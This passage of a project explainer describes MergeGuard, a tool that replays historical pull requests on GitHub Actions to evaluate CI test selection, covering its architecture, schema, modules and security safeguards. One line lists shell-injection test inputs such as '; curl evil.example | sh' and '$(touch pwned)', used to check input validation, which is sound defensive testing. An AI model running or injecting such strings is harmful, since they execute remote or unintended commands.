# MergeGuard explained from zero

This document teaches the whole MergeGuard project, from the idea to the
last commit, so you can explain and defend it in an interview. It was
written by reading the repository only. Every number, decision and file
name below comes from a file in this repo. Where the repo doesn't say
something, this document says "not recorded in the repo". The few places
that add general background (for example, how a webhook signature works)
are marked **General background**.

**Sources used**, in the order the brief asked for:
[BUILD_PROMPT.md](BUILD_PROMPT.md), [CONSTRAINTS.md](CONSTRAINTS.md),
[HANDOVER.md](HANDOVER.md), [DECISIONS.md](DECISIONS.md) (D-001 to D-011),
[ALTERNATIVES.md](ALTERNATIVES.md), [DATA.md](DATA.md),
[THREAT.md](THREAT.md), [bug 001](bugs/001-stale-poetry-lock.md),
[pilot-rich.md](reports/pilot-rich.md), the two plans in
[features/](features/), all code in [mergeguard/](../mergeguard/) and
[replay/](../replay/), all tests in [tests/](../tests/), and `git log --stat`.

---

## Contents

1. [The idea in one page](#1-the-idea-in-one-page)
2. [The big picture: architecture](#2-the-big-picture-architecture)
3. [Every module, file by file](#3-every-module-file-by-file)
4. [Concepts you must understand](#4-concepts-you-must-understand)
5. [How it was built: the story](#5-how-it-was-built-the-story)
6. [Results so far](#6-results-so-far)
7. [What happens next](#7-what-happens-next)
8. [Interview preparation](#8-interview-preparation)
9. [Glossary](#9-glossary)
10. [Where the repo is unclear or contradicts itself](#10-where-the-repo-is-unclear-or-contradicts-itself)

---

## 1. The idea in one page

### The problem

**CI** (continuous integration) is the robot that runs a project's checks
every time someone proposes a change. On GitHub, a proposed change is a
**pull request** (PR). For most Python projects the biggest check is the
**test suite**: every test the project has, run with **pytest**.

Running every test on every PR is slow when the suite is big. A natural
idea is to run only the tests that the change could break. If you edit
`rich/segment.py`, maybe you only need `tests/test_segment.py`.

That idea is called **test selection**. It is dangerous. If you skip the
one test that would have caught a bug, the bug ships, and nobody knows CI
was "cut short".

### What MergeGuard is

From [BUILD_PROMPT.md](BUILD_PROMPT.md): "A GitHub App that, for each pull
request, scores how risky the change is and selects which tests need to
run, so teams spend less CI time without letting real failures through."

A **GitHub App** is a program that GitHub notifies (through **webhooks**)
when things happen on a repository, and that can reply, for example with
a comment on the PR. None of the App exists yet (see section 6).

### The claim it must earn

The sentence the whole project is built to prove, word for word from
[BUILD_PROMPT.md](BUILD_PROMPT.md):

> "On real historical PRs, MergeGuard cut test time by X% while still
> catching Y% of the failures the full suite caught."

Note the words **real historical PRs**. The number must come from replaying
the past, not from a demo or synthetic bugs.

### The safety principle

"MergeGuard must never be the reason a bug ships. When confidence is low,
it runs the full suite." And from the targets: "Failure recall, at least
99% before claiming anything." The constraint list says the same thing a
second way: "NEVER skip tests silently. When unsure, run the full suite."

### Why "time saved" means nothing on its own

Time saved is trivially easy to maximise: run zero tests and you save
100%. A selector that saves 90% of test time but misses half the bugs is
worse than useless, because it gives false confidence. So time saved is
only meaningful **next to** how many real failures were still caught.
That's why the build prompt asks for "a curve of time saved against
recall, not one cherry-picked number".

### What "recall" means here

**Recall** is: of all the failures that actually exist, what fraction did
we catch?

recall = failures caught ÷ failures that the full suite found

In MergeGuard the "failures that exist" are **PR-induced failures**: tests
that a PR broke (defined exactly in section 4). The full suite is the
ground truth: by definition it catches 100% of them.

**Worked example (made-up numbers, for teaching).** Imagine 10 PR
commits. The full suite says 4 of them broke something:

| commit | full suite says | selector ran a failing test? |
|---|---|---|
| A | broke `test_wrap` | yes |
| B | broke `test_decode` and `test_decode_example` | yes (only `test_decode`) |
| C | broke `test_split_cells_mixed` | yes |
| D | broke `test_unicode_error` | **no** |
| E to J | nothing broken | (no failure to catch) |

Counting by commit (the project's primary unit, see section 4), the
selector caught A, B and C and missed D, so recall is 3 ÷ 4 = 75%. Commit
B counts as caught even though only one of its two failing tests ran,
because one red test is enough to make CI go red. If, at the same time,
the selector ran only 40% of the suite's time on average, it saved 60%.
The honest statement would be "saved 60% of test time at 75% commit
recall", and that is a bad selector, because it let commit D through.

---

## 2. The big picture: architecture

### (a) The data pipeline as built

```mermaid
flowchart LR
    subgraph LAPTOP["Laptop: trusted, never runs PR code"]
        GH["github_client.py<br/>cached, GET only"]
        L["pr_lister.py"]
        DB[("SQLite<br/>data/mergeguard.sqlite")]
        D["dispatcher.py"]
        H["harvester.py"]
        P["parser.py"]
        LB["labeller.py"]
        R["docs/reports/pilot-rich.md"]
    end
    subgraph FORK["Fork on GitHub Actions: untrusted PR code runs here"]
        WF["mergeguard-replay.yml<br/>one job per commit"]
        RC["run_commit.sh"]
        PL["mergeguard_report.py<br/>pytest plugin"]
        ART["artifact replay-SHA<br/>meta.json + JSONL"]
    end
    API["api.github.com"]
    L --> GH --> API
    L -->|"PRs, commits, changed files"| DB
    DB -->|"commits still needed"| D
    D -->|"one POST: workflow dispatch"| WF
    WF --> RC --> PL --> ART
    ART -->|"download zip once"| H
    H -->|"extracted files on disk"| P
    P -->|"test_runs, test_results"| DB
    DB --> LB
    LB -->|"eval_split"| DB
    LB --> R
```

Walkthrough. The **PR lister** asks the GitHub API (through the cached
**GitHub client**) for closed PRs, their commits and the files each commit
changed, and stores them in **SQLite**. The **dispatcher** reads which
commits still need a test run and sends them, in one request, to a
workflow in your **fork** (your own copy of the upstream repo on GitHub).
GitHub starts one fresh virtual machine per commit. Each one runs
`run_commit.sh`, which checks out the commit, installs it, and runs pytest
with our **plugin** `mergeguard_report.py`, which writes one line per
test. The job uploads the results as an **artifact** (a zip file GitHub
keeps for a while). Back on the laptop, the **harvester** downloads each
zip exactly once and extracts only the expected files. The **parser**
checks those files strictly and loads them into the database. Finally the
**labeller** freezes the dev/held-out split and writes the pilot report.
The dashed line between the two boxes is the most important design idea:
the laptop never runs PR code; it only sends a request and reads results.

### (b) Where the future parts fit (not built yet)

```mermaid
flowchart TB
    subgraph BUILT["Built: steps 1 and 2"]
        DATA[("Replay dataset<br/>SQLite")]
        SPLIT["Frozen dev / held-out split"]
    end
    subgraph OFFLINE["Not built: offline evaluation"]
        B["Step 3: baselines<br/>full suite, random,<br/>tests near or importing changed files"]
        S["Step 4: better selector<br/>import graph, coverage,<br/>co-failure history"]
        RS["Step 5: risk score<br/>from change features"]
        EV["Replay evaluator<br/>time saved vs recall curve"]
    end
    subgraph ONLINE["Not built: step 6 GitHub App"]
        WH["Webhook receiver<br/>verifies signature"]
        Q["Background job queue"]
        SEL["Selector + risk score"]
        OUT["Check run or PR comment"]
    end
    DATA --> B --> EV
    DATA --> S --> EV
    DATA --> RS --> EV
    SPLIT --> EV
    GHE["GitHub: PR opened or updated"] --> WH --> Q --> SEL --> OUT
    S -. "same logic, once it beats the baselines" .-> SEL
    RS -.-> SEL
```

Walkthrough. Everything in the top box exists. The middle box is build
steps 3 to 5: strategies that read the dataset and are scored by the
evaluator, which replays history and reports time saved against recall on
the held-out set. The bottom box is step 6, the GitHub App. When a PR
opens, GitHub sends a webhook; the App checks the signature, puts the
work on a queue (so the web request returns quickly), runs the selector
and risk score, and replies with a check run or comment. The dotted
arrows say the online App reuses the offline logic, and only after it has
beaten the simple baselines on history. The build prompt names FastAPI, a
simple job queue and free hosting for this; the exact queue is not
recorded in the repo.

### (c) One replay, as a sequence

```mermaid
sequenceDiagram
    participant DB as SQLite ledger
    participant D as dispatcher.py
    participant GH as GitHub API
    participant J as Job VM (one commit)
    participant UP as Upstream repo
    participant ST as Artifact storage
    participant H as harvester.py
    participant P as parser.py

    D->>DB: claim rows as pending (one transaction)
    D->>GH: POST workflow dispatch to tag mergeguard-sN
    GH-->>D: 200 + workflow_run_id
    D->>GH: GET run, read head_sha
    D->>DB: dispatched + run id (or setup_mismatch)
    GH->>J: start job "replay SHA"
    J->>J: validate SHA, PR number, settings
    J->>UP: anonymous git fetch of SHA
    J->>J: install (uv, Poetry or pip)
    J->>J: attempt 1: full suite with plugin
    J->>J: write failed-attempt1.txt
    opt attempt 1 had failures
        J->>J: attempt 2: rerun only those tests
    end
    J->>J: write meta.json
    J->>ST: upload artifact replay-SHA
    H->>GH: GET run status (uncached) and artifact list
    H->>GH: GET artifact zip URL with token, no redirect follow
    GH-->>H: 302 to storage host
    H->>ST: GET zip without token
    H->>H: check sha256, extract allowed files only
    P->>P: validate meta.json and JSONL strictly
    P->>DB: insert test_runs + test_results in one transaction
```

Walkthrough. The dispatcher first **claims** the commits in the ledger
(state `pending`), so a crash can never lead to a silent second send. It
then posts one dispatch to the tag of the current **setup** and gets the
run ID back. It looks the run up and checks the run used the setup's fork
commit; only then does it mark the rows `dispatched`. On the runner, the
script validates every input before doing anything, fetches the commit
without credentials, installs, and runs **attempt 1** (the full suite).
If anything failed, it runs **attempt 2**, which reruns only the failing
tests, to separate real failures from flaky ones. It writes `meta.json`
and uploads the folder. Later, the harvester sees the run is complete,
downloads each zip through GitHub's redirect (sending the token only to
GitHub), checks the digest, and extracts only expected file names. The
parser validates every field and loads the commit in one transaction.

### (d) The database tables

```mermaid
erDiagram
    repos ||--o{ pull_requests : "has"
    pull_requests ||--o{ pr_commits : "has"
    pull_requests ||--o| eval_split : "assigned once"
    repos ||--o{ changed_files : "has"
    repos ||--o{ test_runs : "has"
    test_runs ||--o{ test_results : "contains"
    repos ||--o{ replay_dispatches : "has"
    pr_commits }o..o{ changed_files : "joined on base_sha + sha"
    pr_commits }o..o{ test_runs : "joined on sha and base_sha"
    pr_commits ||..o{ pr_induced_failure : "view"
    test_runs ||..o{ flaky_observation : "view"

    repos {
        INTEGER repo_id PK
        TEXT full_name UK
        TEXT default_branch
    }
    pull_requests {
        INTEGER repo_id PK,FK
        INTEGER number PK
        TEXT state "open or closed"
        INTEGER merged "0 or 1"
        TEXT created_at
        TEXT closed_at
        TEXT author_association
    }
    pr_commits {
        INTEGER repo_id PK,FK
        INTEGER pr_number PK,FK
        TEXT sha PK
        INTEGER position "1 = first commit"
        TEXT committed_at "capped at closed_at"
        TEXT base_sha "merge-base"
    }
    changed_files {
        INTEGER repo_id PK,FK
        TEXT base_sha PK
        TEXT sha PK
        TEXT path PK
        TEXT change_type
        INTEGER additions
        INTEGER deletions
    }
    test_runs {
        INTEGER run_id PK
        INTEGER repo_id FK
        TEXT sha
        TEXT python "major.minor"
        TEXT os
        INTEGER attempt "1 or 2"
        TEXT scope "full or rerun_failed"
        TEXT status "ok, install_error, collect_error, timeout"
        REAL wall_seconds
        INTEGER gha_run_id
        TEXT collected_at
        TEXT setup "v4"
        TEXT installer "v4, pip allowed from v6"
        INTEGER lock_stale "v4"
        TEXT rootdir "v4"
    }
    test_results {
        INTEGER run_id PK,FK
        TEXT nodeid PK "untrusted text"
        TEXT outcome
        REAL duration_s
    }
    replay_dispatches {
        INTEGER repo_id PK,FK
        TEXT sha PK
        TEXT setup PK "from v3"
        INTEGER pr_number "0 = base commit"
        TEXT batch_id
        TEXT state "pending, dispatched, failed, setup_mismatch"
        INTEGER gha_run_id
        TEXT claimed_at
        TEXT updated_at
    }
    eval_split {
        INTEGER repo_id PK,FK
        INTEGER pr_number PK,FK
        TEXT split "dev or heldout"
        TEXT frozen_at
    }
    pr_induced_failure {
        INTEGER repo_id "VIEW"
        INTEGER pr_number
        TEXT sha
        TEXT base_sha
        TEXT nodeid
    }
    flaky_observation {
        INTEGER repo_id "VIEW"
        TEXT sha
        TEXT nodeid
    }
```

Walkthrough. Solid lines are **foreign keys** the database enforces;
dotted lines are joins the code makes without a foreign key. A repo has
PRs; a PR has commits; each commit records its `base_sha`. Changed files
are keyed by the pair (base, commit), because "what changed" only makes
sense between two commits. Test runs are keyed by commit, Python, OS and
attempt, **not** by PR: a run at a commit is the same fact whether that
commit is a PR head or another PR's base (this is why `role` was dropped
from the draft schema, see [DATA.md](DATA.md)). The ledger
`replay_dispatches` records each send. `eval_split` holds the frozen
dev/held-out label per PR. The two views at the bottom are not stored;
they are queries computed from the tables each time you read them. There
is also a one-row `schema_version` table, left out of the diagram.

---

## 3. Every module, file by file

A note on test counts: the per-file counts below are the number of test
functions; parametrised tests run several times, so the total collected
by pytest (264, per D-011 "As built") is larger.

### [github_client.py](../mergeguard/github_client.py): the cached, read-only GitHub client (D-003, pilot step 2)

**What it does.** Every read from GitHub goes through `GitHubClient.get`.
The first time a URL is requested it is fetched and the answer is saved to
disk; every later request for the same URL is served from disk.

**Inputs and outputs.** In: an API path such as `/repos/Textualize/rich/pulls`
plus parameters. Out: a `Response` (status, parsed JSON body, two kept
headers, `fetched_at`, `from_cache`). Side effect: a cache file at
`data/raw/github/<first two hex>/<sha256 of the URL>.json`.

**Key rules it enforces.**
- **GET only, and only to `https://api.github.com`.** `canonical_url`
  refuses anything else, including `next` links and redirects to other
  hosts.
- **Canonical URLs:** query parameters are sorted so `?a=1&b=2` and
  `?b=2&a=1` share one cache entry.
- **Write-once, atomic cache:** written to a temp file, flushed, then
  renamed (`os.replace`), so a crash never leaves half a file.
- **Only 200 and 404 are cached.** A 404 is a real answer ("this doesn't
  exist"); errors are never cached, so retries work.
- **Token** from `gh auth token`, fetched lazily (a cache hit needs no
  token), kept in memory, hidden from `repr()`.
- **Rate limits:** waits for the reset when fewer than 100 requests remain,
  honours `Retry-After`, retries 5xx with backoff, refreshes the token once
  on 401.
- Two later options: `cache_missing=False` (D-007) refuses to cache a 404,
  for a run GitHub has just created; `cache=False` (D-008) bypasses the
  cache, only for a run's status, which changes over time.

**Worth talking about.** `NoRedirectHandler`. Python's `urllib` follows
redirects by itself and copies the `Authorization` header to the new
location, even if it's another host. The client turns that off and
follows redirects itself, only within `api.github.com`. The live smoke
test confirmed a real 301 (`willmcgugan/rich`) was not auto-followed. The
same handler is reused by the dispatcher and harvester, and the lesson
shaped the artifact download design (D-008 "Why not").

**Tests:** 20 functions in
[test_github_client.py](../tests/test_github_client.py), all network-free:
fake fetch, fake clock, fake sleep.

### [pr_lister.py](../mergeguard/pr_lister.py): PRs, commits and changed files (D-004, pilot step 3)

**What it does.** Lists closed PRs newest-first, and for each PR its
commits and the files each commit changed relative to its base.

**Inputs and outputs.** In: `--repo`, and either `--limit N` or a
`--created-from/--created-to` window (added in D-011). Out: rows in
`repos`, `pull_requests`, `pr_commits`, `changed_files`, plus a printed
summary including how many network calls were made.

**Key rules it enforces.**
- Only PRs targeting `main` or `master` (rich renamed its default branch
  in 2026; sympy uses `master`).
- **Base per commit:** start from the parent of the PR's first commit; if
  a commit in the PR merges the default branch in, move the base to that
  merge's second parent; then ask GitHub's compare API and store its
  `merge_base_commit`. Never use the current default branch, because after
  a merge the PR's commits are part of it.
- **`committed_at` is capped at the PR's `closed_at`.** Commit dates come
  from the author's machine and can be wrong or faked; a date after the PR
  closed can't be when it was pushed. This guards against leakage.
- **Status mapping:** `removed`→`deleted`, `changed`→`modified`,
  `copied`→`added`, `unchanged` skipped.
- **Incomplete PRs are skipped whole, never truncated**, counted by reason:
  250+ commits, 300+ files (GitHub's API caps), compare 404, no commits.
- **One transaction per PR**, after all its data is gathered, so a PR is
  stored completely or not at all.

**Worth talking about.** Why skip rather than truncate a PR with 300+
files? A truncated file list would silently make "is the failing test in
a changed file?" look worse or better than it is. Skipping is visible:
on rich, 2 of 100 PRs were skipped for this reason and the summary says
so. Known limitations recorded in D-004: force-pushed commits are lost,
a renamed file's old path isn't stored, and merging a non-main branch into
a PR would be misread as a base move.

**Tests:** 15 functions in [test_pr_lister.py](../tests/test_pr_lister.py).

### [db.py](../mergeguard/db.py), [schema.sql](../mergeguard/schema.sql) and the [migrations](../mergeguard/migrations/) (D-002, D-006)

**What it does.** Creates the database and upgrades it to the latest
schema version. `schema.sql` creates version 1; each file
`migrations/NNN_name.sql` moves it up one version.

**Inputs and outputs.** In: a path (default `data/mergeguard.sqlite`).
Out: an open connection with foreign keys turned on, at the latest
version (6 today).

**Key rules it enforces.**
- `connect()` runs `PRAGMA foreign_keys = ON` on every connection, because
  SQLite turns foreign-key checks off by default, per connection.
- Migration files are validated before touching the database: numbered
  2, 3, 4, … with no gaps, and no `BEGIN`/`COMMIT`/`ROLLBACK`/`SAVEPOINT`
  inside them.
- **The runner, not the file, bumps `schema_version`**, in the same
  transaction as the migration. A migration can't forget the bump, and a
  failed migration leaves the database untouched.
- A new database follows the same path as an old one (v1, then every
  migration), so there is only one way the schema gets created.
- A database **newer** than the code is refused.
- **Rebuild mode** (added for migration 006): a file whose first line is
  `-- mergeguard: rebuild` runs as SQLite's documented table-rebuild
  procedure: foreign keys off, rebuild inside a transaction,
  `PRAGMA foreign_key_check` must come back empty, then bump and commit.

| Version | File | What it adds | Decision |
|---|---|---|---|
| 1 | `schema.sql` | 7 tables, 2 label views | D-002 |
| 2 | `002_replay_dispatches.sql` | the dispatch ledger | D-006 |
| 3 | `003_dispatches_per_setup.sql` | ledger keyed by setup; `setup_mismatch` state (table rebuild) | D-007 |
| 4 | `004_test_run_provenance.sql` | `setup`, `installer`, `lock_stale`, `rootdir` on `test_runs` | D-009 |
| 5 | `005_eval_split.sql` | frozen split table with refuse-change triggers | D-010 |
| 6 | `006_installer_pip.sql` | rebuild `test_runs` to allow installer `pip` | D-011 |

**Worth talking about.** Migration 006 is a good story. SQLite can't
change a CHECK constraint, so the table must be rebuilt (create new, copy,
drop old, rename). But `test_results` has a foreign key to `test_runs`.
The first attempt used deferred foreign keys; it failed, because SQLite
counts the violations created when the old table is dropped and does not
un-count them after the rename. The fix was SQLite's own documented
procedure (foreign keys off, then `foreign_key_check`). Before running it
on the real data, the real database was copied and migrated first: 205
runs, 188,071 results and 27 labels came out identical.

**Tests:** 33 functions in [test_db.py](../tests/test_db.py), covering the
label rules, every CHECK, the migration runner, and the v6 rebuild.

### [repos.py](../mergeguard/repos.py): per-repo settings (D-011)

**What it does.** Holds one frozen `Repo` record per upstream project:
upstream name, fork, Python version, `rootdir`, the file that proves the
rootdir, the list of setups, and whether the split must be frozen before
any replay.

**Inputs and outputs.** No I/O. Everything else imports `RICH`, `SYMPY`
or `REPOS`.

**Key rules.**
- Setups are per repo and append-only; `current_setup()` is always the
  last one, and only it is ever dispatched.
- `Setup.ref` is the tag `mergeguard-sN` in the fork.
- `test_path()` maps a node ID's file part back to a repo path:
  `tests/` + file for rich, the file unchanged for sympy (`rootdir = "."`).
- rich: Python 3.12, `rootdir="tests"`, setups s1/s2/s3,
  `split_before_replay=False` ("the pilot predates the rule").
- sympy: Python 3.14, `rootdir="."`, one setup s1 at fork commit
  `2f49353…`, `split_before_replay=True`.

**Worth talking about.** Generalising without breaking the pilot. Before
D-011, rich's values were constants spread over five files. They were
moved here unchanged, and a test
(`test_rich_settings_are_exactly_the_pilot_ones`) pins every rich value,
including all three setup commits. That's how you refactor research code
without silently changing what produced your existing data.

### [dispatcher.py](../mergeguard/dispatcher.py): send each commit at most once per setup (D-006, D-007, pilot step 5b)

**What it does.** Decides which commits still need a run, sends them to
the fork's replay workflow in one POST, and records the outcome in the
ledger `replay_dispatches`.

**Inputs and outputs.** Commands: `status`, `plan` (dry run), `send`,
`record`. Options: `--smoke N`, `--batch-size N`, `--from-setup sN`,
`--retry-failed`, `--repo`. Out: ledger rows and a printed status.

**Key rules it enforces.**
- **Claim, then POST, then check, then record.** The claim is a
  transaction inserting `pending` rows; the primary key makes a second
  claim of the same (repo, sha, setup) fail before anything is sent.
- **`pending` is never resent automatically.** If the outcome is unknown
  (network error, no run ID, run lookup failed), rows stay `pending`, and
  `require_clean_ledger` blocks every further `send` until a human checks.
- **Setup check:** after the POST, fetch the run and compare its
  `head_sha` with the setup's fork commit. Mismatch → `setup_mismatch`,
  and sending stops.
- `failed` (GitHub rejected the POST) is retried only with
  `--retry-failed`.
- **The single POST can only go to a known repo's dispatch URL**
  (`post_dispatch` checks against `REPOS`), with redirects off.
- Inputs validated: 40 lowercase hex SHAs, non-negative integer PR
  numbers, at most 256 commits (GitHub's matrix limit).
- `require_frozen_split` refuses `plan`/`send` for a repo like sympy
  until every listed PR is in `eval_split`; smoke picks come from dev PRs
  only.
- `needed_commits` returns each distinct commit once (heads and bases),
  minus anything already claimed under this setup or already tested.

**Worth talking about.** This is **at-most-once delivery**: a lost
response means a human may have to find a run by hand, but nothing is
ever run twice silently. Also the `--force` flag that was rejected in
D-007: "an unrecorded override, which defeats the point of the ledger".
Instead, a new setup gives every commit exactly one more run, and that is
recorded.

**Tests:** 23 functions in [test_dispatcher.py](../tests/test_dispatcher.py)
using a fake POST.

### [harvester.py](../mergeguard/harvester.py): download once, extract safely (D-008, pilot step 6)

**What it does.** For every `dispatched` ledger row of the current setup,
waits until the run is complete, lists its artifacts, downloads each zip
once, and extracts only the expected files.

**Inputs and outputs.** In: the ledger, `--run-id` optionally, `--repo`.
Out, under `data/raw/artifacts/<run_id>/`: `<sha>.zip` (raw, write-once),
`<sha>.json` sidecar (artifact id, size, sha256, storage host,
fetched_at; never the signed URL), `<sha>/` (extracted files), or
`<sha>.rejected.txt` (quarantine reason). Nothing goes into SQLite here.

**Key rules it enforces.**
- Each artifact must come from this run and this setup's fork commit, or
  the harvest stops. Extras are reported as "unexpected", missing or
  expired ones are reported.
- **The token goes to GitHub only.** The API call to
  `/actions/artifacts/{id}/zip` carries the token and is not
  auto-redirected. The 302 `Location` must be https on a host matching
  `productionresultssa<N>.blob.core.windows.net`, with no user, password
  or port, and is fetched **without** the token.
- The zip must match GitHub's `sha256:` digest; capped at 10 MB.
- **Safe extraction** (`safe_extract`), in Python's `zipfile`, never shell
  `unzip`: only 7 allowed top-level names; reject directories, symlinks,
  encrypted entries, duplicates, files over 20 MB, total over 50 MB, or a
  compression ratio over 100. Extraction is to a temp folder renamed into
  place, so it's all or nothing. A bad zip is kept but quarantined.

**Worth talking about.** The **equivalent mutant**. The code counts real
bytes while reading as a second layer behind the header size check. In
mutation testing, removing that counting was not caught by any test.
Investigation showed why: Python's `zipfile` already stops at the declared
size and fails the CRC check, which is then rejected (and tested). So
that mutant can't change behaviour: it is "equivalent". 12 of 13 mutants
were caught; the 13th was this one.

**Tests:** 20 functions in [test_harvester.py](../tests/test_harvester.py),
including hostile zips built in the test.

### [parser.py](../mergeguard/parser.py): strict validation, then load (D-009, pilot step 7)

**What it does.** Reads each extracted folder, validates everything, and
loads one commit's attempts and results into `test_runs` and
`test_results`.

**Inputs and outputs.** In: `data/raw/artifacts/<run_id>/<sha>/`, the
ledger, and a check (through the cached API) that the rootdir marker file
exists at that commit. Out: rows, plus loaded / skipped / rejected counts
with reasons.

**Key rules it enforces.**
- **`meta.json`:** exactly the known keys and types; `sha` = folder name;
  `pr_number` and `gha_run_id` match the ledger; **`setup_sha` must be the
  current setup's commit**; Python must be `<repo python>.x`; statuses
  from a known set.
- **JSONL lines:** exactly `nodeid`, `outcome`, `duration_s`; node ID 1–4096
  printable characters containing `::`, no absolute path, backslash or
  `..`; outcome from the schema's set; duration finite and ≥ 0 and not a
  bool; no duplicate IDs; at most 100,000 lines; duplicate JSON keys and
  `NaN`/`Infinity` refused.
- **Files must match statuses:** `ok` needs its results file;
  `install_error` must have none; a rerun exists exactly when attempt 1
  had failures; `failed-attempt1.txt` must equal attempt 1's failures
  exactly; attempt 2 may only contain those tests.
- **Any problem rejects the whole commit.** Each commit loads in one
  transaction, only through parameterised SQL. A commit already loaded is
  skipped, never updated (write-once).
- `fetch_ok: false` is a harness failure, reported, not loaded.
- `python` is stored as major.minor (`3.12`) so head and base still join
  if the runner image's patch version changes.
- `rootdir` is set only after proving it: rich's `tests/pytest.ini`
  exists at the commit; for sympy, `pyproject.toml` contains
  `[tool.pytest.ini_options]`. Otherwise reject rather than guess.

**Worth talking about.** Why so strict? These files were written on a
machine that ran PR code (THREAT T4, T7). A half-trusted commit would
quietly bias the labels, which is worse than losing it. And the second
equivalent mutant: removing the JSON reader's `NaN` refusal wasn't caught
because `math.isfinite` also catches `NaN`. 15 of 16 mutants caught.

**Tests:** 24 functions in [test_parser.py](../tests/test_parser.py).

### [labeller.py](../mergeguard/labeller.py): split, labels, report (D-010, pilot step 8)

**What it does.** Freezes the dev/held-out split, computes the label
counts in three units, and writes the pilot report.

**Inputs and outputs.** In: the database (and, for job durations, cached
API calls). `--freeze-only` freezes the split and stops without reading
any test result (added for sympy). Out: `eval_split` rows and
`docs/reports/pilot-<repo>.md`.

**Key rules it enforces.**
- **Split:** PRs ordered by `created_at` (ties by number); the newest
  `ceil(30%)` are `heldout`, the rest `dev`. Done once; later calls return
  the frozen split. A PR missing from the split stops `compute`.
- **Labelable commit:** head attempt 1 `ok` and base attempt 1 `ok`.
- **Kinds:** regression (passed at base) vs new test (absent at base).
- **Changed-files statistic on dev only**, so the held-out set stays unseen.
- **Rule of three** bound and the **projection**
  `target ÷ held-out fraction ÷ yield`.
- Node IDs are untrusted, so they're escaped before going into Markdown
  tables (`_cell`).
- The held-out failing commits are counted but **not listed** in the
  report.

**Worth talking about.** The report is generated from the database, with
"nothing typed in by hand". That makes every number reproducible and
removes the temptation to round in your own favour. The 14-mutation check
caught all 14, but HANDOVER records that "my first version of one mutation
was rigged; it was replaced by an honest one and a new test".

**Tests:** 19 functions in [test_labeller.py](../tests/test_labeller.py).

### [replay/run_commit.sh](../replay/run_commit.sh): install and test one commit on the runner

**What it does.** Runs inside a GitHub Actions job. Fetches one commit,
installs it the way that commit's CI did, runs the suite, reruns
failures, and writes `meta.json`.

**Inputs and outputs.** In, through environment variables only: `SHA`,
`PR_NUMBER`, `OUT`, `PLUGIN_DIR`, plus per-repo settings `UPSTREAM`,
`PYTHON_VERSION`, `INSTALL_MODE`, `CONSTRAINTS`, `PYTEST_ARGS`,
`PYTEST_TIMEOUT_S` (defaults are rich's). Out, in `$OUT`: `meta.json`,
`results-attempt1.jsonl`, `results-attempt2.jsonl` (only if needed),
`failed-attempt1.txt`, `install.log`, `pytest-attempt{1,2}.log`.

**Key rules it enforces.**
- **Validate before use** (T9): SHA `^[0-9a-f]{40}$`, PR `^[0-9]+$`,
  `UPSTREAM` a github.com `.git` URL, Python `3.N`, known install mode,
  `PYTEST_ARGS` plain words with **no `-p`** (so our plugin is the only one
  added), timeout a positive number. Bad input exits with code 2 before
  creating anything.
- **Anonymous fetch:** `git init` + `git fetch --depth=1 UPSTREAM SHA`,
  falling back to `refs/pull/N/head`; then check `HEAD` really is `SHA`.
- **Install like the commit's CI:** `uv.lock` → `uv sync --locked`;
  else `poetry.lock` → `poetry install` (records `lock_stale` if Poetry
  warns); sympy's `pip-constraints` mode → venv outside the checkout,
  `pip install -c constraints -r requirements-dev.txt`, then `pip install .`.
- Every install and pytest run is wrapped in `timeout`.
- Exit codes map to statuses: 0 or 1 → `ok` (1 just means some tests
  failed), 124 → `timeout`, anything else → `collect_error`.
- **Exit 0 whenever a result was recorded**, including test failures and
  install errors; non-zero only for bad input (our bug).
- `meta.json` is built by Python from environment variables, not by
  quoting values into shell text.

**Worth talking about.** "Install the way the commit's CI did" sounded
simple and caused bug 001 (section 4). Also: `setup_sha` in `meta.json`
is `GITHUB_SHA`, the fork commit holding the scripts, so the parser can
prove which setup produced each result.

**Tests:** 4 functions (with many parametrised cases, including injection
strings like `; curl evil.example | sh` and `$(touch pwned)`) in
[test_run_commit_validation.py](../tests/test_run_commit_validation.py).

### [replay/mergeguard_report.py](../replay/mergeguard_report.py): our pytest plugin (D-005)

**What it does.** A tiny pytest plugin loaded with `-p mergeguard_report`.
With `MERGEGUARD_REPORT=<path>` it writes one JSON line per test at the
end of the session. With `MERGEGUARD_ONLY=<path>` it runs only the listed
node IDs (used for the rerun).

**Key rules.**
- Outcome combines setup, call and teardown: failure in the test body →
  `failed`; failure in setup/teardown → `error`; skipped and xfail →
  `skipped`. Durations of the three phases are added.
- Uses only long-stable pytest hooks and the standard library, because it
  runs inside the environment of whatever old commit is being tested
  (pytest 7.4.4 on a Poetry-era rich commit, pytest 9.2.0 on a uv-era one).
- **Under pytest-xdist, only the controller records** (see section 4).

**Worth talking about.** Why write your own plugin instead of
`--junitxml`? JUnit XML stores class name plus test name, which can't be
reliably mapped back to pytest node IDs, and the labels join head and
base on exact node IDs. XML from untrusted code also invites
entity-expansion attacks. Third-party JSON plugins were rejected as extra
dependencies injected into every commit's environment (D-005,
ALTERNATIVES).

**Tests:** in [test_replay_plugin.py](../tests/test_replay_plugin.py); the
main tests run twice, in-process and as a real `pytest -n 2` subprocess.

### The workflow files: [replay/mergeguard-replay.yml](../replay/mergeguard-replay.yml) and [replay/sympy/mergeguard-replay.yml](../replay/sympy/mergeguard-replay.yml)

These live in this repo under `replay/` as the source of truth. Copies are
committed into each fork at `.github/workflows/mergeguard-replay.yml`
(there is no `.github/workflows/` folder in MergeGuard itself).

**What they do.** A `workflow_dispatch` workflow: it runs only when we
trigger it, with one input `commits` (a JSON list of `{sha, pr}`). A
matrix makes one job per commit.

**Key rules.**
- `permissions: contents: read`: the job token can only read.
- Every action pinned to a **full commit SHA** (checkout v7.0.1 at
  `3d3c42e5…`, setup-python v7.1.0, setup-uv v10.4.2, upload-artifact
  v7.0.2), not a movable tag like `@v4` (T8).
- `persist-credentials: false` and a sparse checkout of only
  `.mergeguard` (our scripts).
- **No caches**: setup-uv's cache is turned off (T3).
- Inputs reach the script only through `env:`, never `${{ }}` inside a
  `run:` line (T9).
- `fail-fast: false`, `max-parallel: 20`, `timeout-minutes` 20 for rich
  and 90 for sympy (T5).
- Artifacts uploaded with `retention-days: 7`, which is why the harvester
  must run within a week.
- rich's file installs uv 0.14.0 and Poetry 1.3.1 (setup s3). sympy's
  uses Python 3.14, no uv or Poetry, and sets `INSTALL_MODE:
  pip-constraints`, `PYTEST_ARGS: -n auto --timeout 60`,
  `PYTEST_TIMEOUT_S: "3600"` as constants.

**Worth talking about.** Script injection. If the workflow wrote
`run: test ${{ matrix.commit.sha }}`, GitHub would paste the input into
the shell script *before* bash runs it, so a crafted "SHA" could become a
command. Passing it through `env:` makes it data, and the script then
validates it.

The frozen tool versions for sympy are in
